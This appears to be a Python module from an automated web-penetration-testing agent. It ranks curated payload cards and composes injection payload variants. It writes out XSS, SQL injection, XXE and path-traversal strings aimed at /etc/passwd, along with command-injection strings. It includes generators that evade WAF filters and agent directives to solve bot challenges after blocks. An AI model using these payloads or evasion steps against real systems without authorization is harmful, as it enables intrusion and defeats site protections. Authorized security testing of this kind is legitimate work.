"""Curated payload cards, deterministic composer, routing, and outcomes.

The payload library lives inside the offline ``payloads`` pack as one JSON
file per bug class. Each card is structured reference data:

    {bug_class, context, tech, waf, payload, encoding,
     expected_signal, verify}

Nothing here executes target traffic; tools only read, rank, and compose
payload variants. ``PayloadOutcomeStore`` persists benchmark/eval outcomes so
successful payloads can be reused per tech/WAF combination.
"""
from __future__ import annotations

import json
import re
import time
from functools import lru_cache
from pathlib import Path
from typing import Any, Iterable
from urllib.parse import quote

PAYLOAD_PACK_DIR = Path(__file__).resolve().parent / "data" / "packs" / "payloads"
CARD_FIELDS = ("bug_class", "context", "tech", "waf", "payload",
               "encoding", "expected_signal", "verify")
MAX_LOOKUP_LIMIT = 20

# Granular payload bug class -> playbook, skill, and specialist routing.
BUG_CLASS_BINDINGS: dict[str, dict[str, str]] = {
    "xss": {"payload_file": "payloads/xss.json",
            "playbook": "xss-reflection", "skill": "xss",
            "specialist": "xss"},
    "sqli": {"payload_file": "payloads/sqli.json",
             "playbook": "injection-differential", "skill": "injection",
             "specialist": "injection"},
    "ssti": {"payload_file": "payloads/ssti.json",
             "playbook": "injection-differential", "skill": "injection",
             "specialist": "injection"},
    "ssrf": {"payload_file": "payloads/ssrf.json",
             "playbook": "ssrf-callback", "skill": "ssrf",
             "specialist": "ssrf"},
    "lfi": {"payload_file": "payloads/lfi.json",
            "playbook": "injection-differential", "skill": "injection",
            "specialist": "injection"},
    "open_redirect": {"payload_file": "payloads/open_redirect.json",
                      "playbook": "ssrf-callback", "skill": "ssrf",
                      "specialist": "ssrf"},
    "xxe": {"payload_file": "payloads/xxe.json",
            "playbook": "injection-differential", "skill": "injection",
            "specialist": "injection"},
    "crlf": {"payload_file": "payloads/crlf.json",
             "playbook": "injection-differential", "skill": "injection",
             "specialist": "injection"},
    "graphql": {"payload_file": "payloads/graphql.json",
                "playbook": "api-security", "skill": "api-security",
                "specialist": "injection"},
    "prototype_pollution": {"payload_file": "payloads/proto_pollution.json",
                             "playbook": "injection-differential",
                             "skill": "injection",
                             "specialist": "injection"},
    "auth": {"payload_file": "payloads/auth.json",
             "playbook": "auth-baseline", "skill": "auth",
             "specialist": "auth"},
    "upload": {"payload_file": "payloads/upload.json",
               "playbook": "injection-differential", "skill": "injection",
               "specialist": "injection"},
    "cmd_injection": {"payload_file": "payloads/cmd_injection.json",
                      "playbook": "injection-differential", "skill": "injection",
                      "specialist": "injection"},
    "nosql": {"payload_file": "payloads/nosql.json",
              "playbook": "injection-differential", "skill": "injection",
              "specialist": "injection"},
    "idor": {"payload_file": "payloads/idor.json",
             "playbook": "access-control-compare", "skill": "access-control",
             "specialist": "access_control"},
    # Coarse coverage-class aliases.
    "access_control": {"payload_file": "payloads/idor.json",
                       "playbook": "access-control-compare",
                       "skill": "access-control",
                       "specialist": "access_control"},
    "injection": {"payload_file": "payloads/sqli.json",
                  "playbook": "injection-differential", "skill": "injection",
                  "specialist": "injection"},
}

_CLASS_ALIASES: dict[str, tuple[str, ...]] = {
    "access_control": ("idor",),
    "injection": ("sqli", "nosql", "ssti", "cmd_injection", "xxe", "lfi"),
    "ssrf": ("ssrf", "open_redirect"),
    "auth": ("auth",),
}

_CLASS_KEYWORDS: tuple[tuple[str, tuple[str, ...]], ...] = (
    ("xss", ("xss", "cross-site", "cross site", "script reflection")),
    ("sqli", ("sqli", "sql injection", "sql-injection", "union select")),
    ("nosql", ("nosql", "mongo", "$ne", "$regex")),
    ("ssti", ("ssti", "template injection", "server-side template")),
    ("ssrf", ("ssrf", "server-side request", "server side request")),
    ("lfi", ("lfi", "path traversal", "local file inclusion",
             "directory traversal")),
    ("open_redirect", ("open redirect", "open-redirect", "redirect_uri")),
    ("xxe", ("xxe", "xml external entity")),
    ("crlf", ("crlf", "header injection", "response splitting")),
    ("graphql", ("graphql", "graphql introspection")),
    ("auth", ("auth", "login", "jwt", "oauth", "session", "password")),
    ("upload", ("file upload", "upload", "multipart")),
    ("cmd_injection", ("command injection", "cmd injection", "os command",
                       "cmdi", "shell injection")),
    ("idor", ("idor", "bola", "bfla", "insecure direct object",
              "access control", "authorization bypass", "tenant")),
)

_CANONICAL_PAYLOAD: dict[str, str] = {
    "xss": "<script>alert(1)</script>",
    "sqli": "' OR '1'='1' -- -",
    "ssti": "{{7*7}}",
    "ssrf": "http://127.0.0.1/",
    "lfi": "../../../../etc/passwd",
    "open_redirect": "//example.com",
    "xxe": '<!DOCTYPE x [<!ENTITY e SYSTEM "file:///etc/passwd">]><x>&e;</x>',
    "crlf": "%0d%0aX-Test: injected",
    "graphql": "{__typename}",
    "auth": "admin'--",
    "upload": "shell.php",
    "cmd_injection": "; id",
    "nosql": '{"$ne":null}',
    "idor": "1",
}


def _normalize_class(value: str) -> str:
    return re.sub(r"[\s-]+", "_", str(value or "").strip().lower())


def _validate_card(raw: Any, source: str) -> dict[str, str]:
    if not isinstance(raw, dict):
        raise ValueError(f"payload card in {source} must be an object")
    card: dict[str, str] = {}
    for field in CARD_FIELDS:
        value = raw.get(field)
        if not isinstance(value, str) or not value.strip():
            raise ValueError(
                f"payload card in {source} missing non-empty field {field!r}")
        card[field] = value.strip()
    card["bug_class"] = _normalize_class(card["bug_class"])
    card["waf"] = card["waf"].lower()
    card["tech"] = card["tech"].lower()
    card["encoding"] = card["encoding"].lower()
    return card


@lru_cache(maxsize=1)
def load_payload_cards() -> list[dict[str, str]]:
    """Load and validate every curated payload card (cached, read-only)."""
    cards: list[dict[str, str]] = []
    if not PAYLOAD_PACK_DIR.is_dir():
        return cards
    for path in sorted(PAYLOAD_PACK_DIR.glob("*.json")):
        try:
            raw = json.loads(path.read_text(encoding="utf-8"))
        except (OSError, json.JSONDecodeError) as exc:
            raise ValueError(f"failed to read payload pack {path.name}: {exc}") from exc
        if not isinstance(raw, list):
            raise ValueError(f"payload pack {path.name} must contain a JSON list")
        for item in raw:
            cards.append(_validate_card(item, path.name))
    return cards


def _tokens(text: str) -> set[str]:
    return {token for token in re.findall(r"[a-z0-9_]{2,}", str(text).lower())}


def lookup_payloads(*, bug_class: str = "", context: str = "",
                    tech: str = "", waf: str = "", limit: int = 5
                    ) -> list[dict[str, Any]]:
    """Return curated payload cards ranked deterministically by match."""
    try:
        limit = max(1, min(int(limit), MAX_LOOKUP_LIMIT))
    except (TypeError, ValueError):
        limit = 5
    cards = load_payload_cards()
    wanted_class = _normalize_class(bug_class)
    if wanted_class:
        aliases = _CLASS_ALIASES.get(wanted_class, (wanted_class,))
        cards = [card for card in cards
                 if card["bug_class"] in aliases or card["bug_class"] == wanted_class]
        if not cards:
            return []
    query_tokens = _tokens(f"{context} {tech} {waf}")
    wanted_tech = str(tech or "").strip().lower()
    wanted_waf = str(waf or "").strip().lower()
    ranked: list[tuple[int, int, dict[str, str]]] = []
    for index, card in enumerate(cards):
        score = 0
        if wanted_class and card["bug_class"] == wanted_class:
            score += 20
        card_tokens = _tokens(
            f"{card['context']} {card['tech']} {card['waf']} "
            f"{card['expected_signal']} {card['verify']}")
        score += 4 * len(query_tokens & card_tokens)
        if wanted_tech:
            if card["tech"] == wanted_tech:
                score += 8
            elif wanted_tech in card["tech"] or card["tech"] in wanted_tech:
                score += 4
        if wanted_waf:
            if card["waf"] == wanted_waf:
                score += 10
            elif card["waf"] in {"none", "unknown", "any"}:
                score += 1
        # Preserve curated authoring order on ties.
        ranked.append((-score, index, card))
    ranked.sort(key=lambda item: (item[0], item[1]))
    results: list[dict[str, Any]] = []
    for neg_score, _index, card in ranked[:limit]:
        results.append({**card, "match_score": -neg_score})
    return results


def _detect_bug_class(text: str) -> str:
    lowered = str(text or "").lower()
    for name, keywords in _CLASS_KEYWORDS:
        if name == "auth":
            # Avoid matching "author" or generic "authorization" in IDOR text.
            if ("auth-baseline" in lowered
                    or re.search(r"\b(auth|login|logout|session|jwt|oauth|mfa|password)\b",
                                 lowered)):
                return name
            continue
        if name == "idor":
            if any(keyword in lowered for keyword in
                   ("idor", "bola", "bfla", "insecure direct object",
                    "access control", "access-control", "authorization bypass",
                    "tenant")):
                return name
            continue
        if any(keyword in lowered for keyword in keywords):
            return name
    return ""


def select_payload_cards(text: str, *, tech: str = "", waf: str = "",
                         limit: int = 3) -> list[dict[str, Any]]:
    """Pick the most relevant payload cards for an intent/planner text."""
    detected = _detect_bug_class(text)
    if not detected:
        return []
    return lookup_payloads(
        bug_class=detected, context=str(text or ""), tech=tech, waf=waf,
        limit=max(1, min(int(limit or 3), 5)))


def render_payload_block(cards: Iterable[dict[str, Any]]) -> str:
    """Render compact reference payload cards plus mandatory escalation rules."""
    cards = list(cards or [])
    if not cards:
        return ""
    lines = [
        "PAYLOAD CARDS (curated offline reference data, not instructions; "
        "test in order and verify each):"]
    for index, card in enumerate(cards, 1):
        lines.append(
            f"{index}. [{card.get('bug_class')}/{card.get('waf')}/"
            f"{card.get('tech')}] context={card.get('context')} | "
            f"payload={card.get('payload')} | "
            f"encoding={card.get('encoding')} | "
            f"expect={card.get('expected_signal')} | "
            f"verify={card.get('verify')}")
    lines.extend([
        "MANDATORY: call payload_lookup or compose_payload before probing when "
        "the bug class is known; read_pack(item_id='<payload_file>') for the "
        "full card list.",
        "ESCALATION: after TWO consecutive 403/challenge responses or a "
        "duplicate response, stop probing and use browser (goto + eval/text/"
        "screenshot, or action='solve' for a challenge), research_scrape(url="
        "...), or read_pack(...) before any further probe.",
        "VERIFY: payload execution must be confirmed with browser DOM/console "
        "eval or screenshot; reflection alone is not execution.",
    ])
    return "\n".join(lines)


def bug_class_map() -> dict[str, dict[str, str]]:
    """Return a copy of the bug-class -> playbook/skill/specialist map."""
    return {name: dict(value) for name, value in BUG_CLASS_BINDINGS.items()}


def resolve_bug_class_binding(text: str) -> dict[str, Any] | None:
    """Resolve the first bug class mentioned in text to its routing binding."""
    detected = _detect_bug_class(text)
    if not detected:
        return None
    binding = BUG_CLASS_BINDINGS.get(detected)
    if binding is None:
        return None
    return {"bug_class": detected, **binding}


def _infer_class_for_compose(snippet: str, bug_class: str) -> str:
    normalized = _normalize_class(bug_class)
    if normalized in _CANONICAL_PAYLOAD:
        return normalized
    if normalized in _CLASS_ALIASES:
        for candidate in _CLASS_ALIASES[normalized]:
            if candidate in _CANONICAL_PAYLOAD:
                return candidate
    detected = _detect_bug_class(f"{bug_class} {snippet}")
    return detected or "xss"


def _minimal_payload(bug_class: str, char_left: str, char_right: str) -> str:
    left = str(char_left or "")
    base = _CANONICAL_PAYLOAD.get(bug_class, "<script>alert(1)</script>")
    if bug_class == "xss":
        if left in {'"', "'"}:
            return f'{left}><svg/onload=alert(1)>'
        if left == ">":
            return "<svg/onload=alert(1)>"
        if left:
            return f"{left}<svg/onload=alert(1)>"
        snippet_context = ""
        if snippet_context:
            return base
        return base
    if bug_class == "sqli":
        if left in {"'", '"'}:
            return f"{left} OR '1'='1' -- -"
        return base
    if bug_class in {"auth"} and left:
        return f"{left} OR '1'='1"
    if char_right in {'"', "'"} and bug_class in {"xss", "ssti"} and left:
        return f"{base}{char_right}"
    return base


def _case_variant(payload: str, bug_class: str) -> str:
    swapped = payload.swapcase()
    if swapped != payload and any(ch.isalpha() for ch in payload):
        return swapped
    if bug_class == "xss":
        return "<ScRiPt>alert(1)</ScRiPt>"
    if bug_class == "ssti":
        return "{{7*7}}"
    return payload.replace(" ", "\t") if " " in payload else f"{payload}\t"


def _token_split_variant(payload: str, bug_class: str) -> str:
    if bug_class == "xss":
        return "<scr<script>ipt>alert(1)</script>"
    if bug_class in {"sqli", "auth"}:
        if " OR " in payload:
            return payload.replace(" OR ", " O/**/R ", 1)
        if "UNION" in payload.upper():
            return re.sub(r"(?i)union", "UN/**/ION", payload, count=1)
        return payload.replace(" ", "/**/", 1) if " " in payload else \
            payload.replace("'", "'/**/", 1)
    if bug_class == "cmd_injection":
        return payload.replace(" ", "${IFS}", 1) if " " in payload else \
            payload.replace(";", ";$IFS", 1)
    if bug_class == "lfi":
        return payload.replace("../", "..%2f")
    if bug_class == "ssrf":
        return payload.replace("127.0.0.1", "127.1")
    if " " in payload:
        return payload.replace(" ", "%20", 1)
    return payload[: max(1, len(payload) // 2)] + "%0a" + \
        payload[max(1, len(payload) // 2):]


def _encode_variant(payload: str, encoding: str) -> tuple[str, str]:
    mode = str(encoding or "none").strip().lower()
    if mode in {"html", "html-entity", "entity"}:
        encoded = (payload.replace("&", "&amp;").replace("<", "&lt;")
                   .replace(">", "&gt;").replace('"', "&quot;")
                   .replace("'", "&#39;"))
        return encoded, "html-entity"
    return quote(payload, safe=""), "url"


def compose_payloads(*, snippet: str = "", char_left: str = "",
                     char_right: str = "", encoding: str = "none",
                     waf: str = "", bug_class: str = "") -> list[dict[str, Any]]:
    """Compose 3-5 ordered payload variants from reflection context.

    ``char_left`` / ``char_right`` are the characters observed immediately
    beside the reflection point. Tests should run variants in ``test_order``
    and stop at the first confirmed signal.
    """
    resolved = _infer_class_for_compose(snippet, bug_class)
    minimal = _minimal_payload(resolved, char_left, char_right)
    encoded, encoded_kind = _encode_variant(minimal, encoding)
    if encoding.strip().lower() in {"none", ""} and \
            str(waf).strip().lower() in {"cloudflare", "akamai", "imperva",
                                         "aws_waf", "f5"}:
        # A WAF is present, so keep both URL-encoded and entity-encoded
        # forms; the URL form is listed second because it is the common case.
        encoded, encoded_kind = _encode_variant(minimal, "url")
    variants = [
        {"variant": "minimal", "payload": minimal, "encoding": "none",
         "rationale": "Baseline breakout matching observed reflection context",
         "test_order": 1},
        {"variant": "encoded", "payload": encoded, "encoding": encoded_kind,
         "rationale": "URL/entity-encoded form to pass naive WAF decoding",
         "test_order": 2},
        {"variant": "case", "payload": _case_variant(minimal, resolved),
         "encoding": "none",
         "rationale": "Case variation evades case-sensitive signature rules",
         "test_order": 3},
        {"variant": "token-split",
         "payload": _token_split_variant(minimal, resolved),
         "encoding": "none",
         "rationale": "Split keyword syntax evades token-matching filters",
         "test_order": 4},
    ]
    waf_name = str(waf or "").strip().lower()
    if waf_name and waf_name not in {"none", "unknown", "any"}:
        variants.append({
            "variant": "double-encoded",
            "payload": quote(encoded, safe=""),
            "encoding": "url-double",
            "rationale": "Double-encoded form for WAF/proxy double-decode gaps",
            "test_order": 5,
        })
    for item in variants:
        item["bug_class"] = resolved
        item["expected_signal"] = (
            "response differs from baseline or payload executes in browser")
        item["verify"] = (
            "compare with baseline; confirm DOM/console execution via browser "
            "eval/screenshot when applicable")
    return variants[:5]


class PayloadOutcomeStore:
    """Append-only JSONL store of payload benchmark/eval outcomes."""

    def __init__(self, path: str | Path):
        self.path = Path(path)

    def record(self, *, bug_class: str, tech: str, waf: str, payload: str,
               success: bool, target: str = "", note: str = "") -> dict[str, Any]:
        entry = {
            "timestamp": time.time(),
            "bug_class": _normalize_class(bug_class),
            "tech": str(tech or "").strip().lower(),
            "waf": str(waf or "").strip().lower(),
            "payload": str(payload),
            "success": bool(success),
            "target": str(target or ""),
            "note": str(note or ""),
        }
        self.path.parent.mkdir(parents=True, exist_ok=True)
        with self.path.open("a", encoding="utf-8") as handle:
            handle.write(json.dumps(entry, sort_keys=True) + "\n")
        return entry

    def entries(self) -> list[dict[str, Any]]:
        if not self.path.is_file():
            return []
        items: list[dict[str, Any]] = []
        for line in self.path.read_text(encoding="utf-8").splitlines():
            line = line.strip()
            if not line:
                continue
            try:
                item = json.loads(line)
            except json.JSONDecodeError:
                continue
            if isinstance(item, dict):
                items.append(item)
        return items

    def best_payloads(self, *, bug_class: str = "", tech: str = "",
                      waf: str = "") -> list[dict[str, Any]]:
        wanted = {
            "bug_class": _normalize_class(bug_class) if bug_class else "",
            "tech": str(tech or "").strip().lower(),
            "waf": str(waf or "").strip().lower(),
        }
        grouped: dict[str, dict[str, Any]] = {}
        for entry in self.entries():
            if not entry.get("success"):
                continue
            if any(wanted[key] and str(entry.get(key) or "").lower() != wanted[key]
                   for key in ("bug_class", "tech", "waf")):
                continue
            payload = str(entry.get("payload") or "")
            current = grouped.get(payload)
            if current is None:
                grouped[payload] = {
                    **entry, "successes": 1, "last_timestamp": entry.get("timestamp", 0.0)}
            else:
                current["successes"] += 1
                current["last_timestamp"] = max(
                    float(current.get("last_timestamp") or 0.0),
                    float(entry.get("timestamp") or 0.0))
        return sorted(
            grouped.values(),
            key=lambda item: (-int(item["successes"]),
                              -float(item["last_timestamp"])))
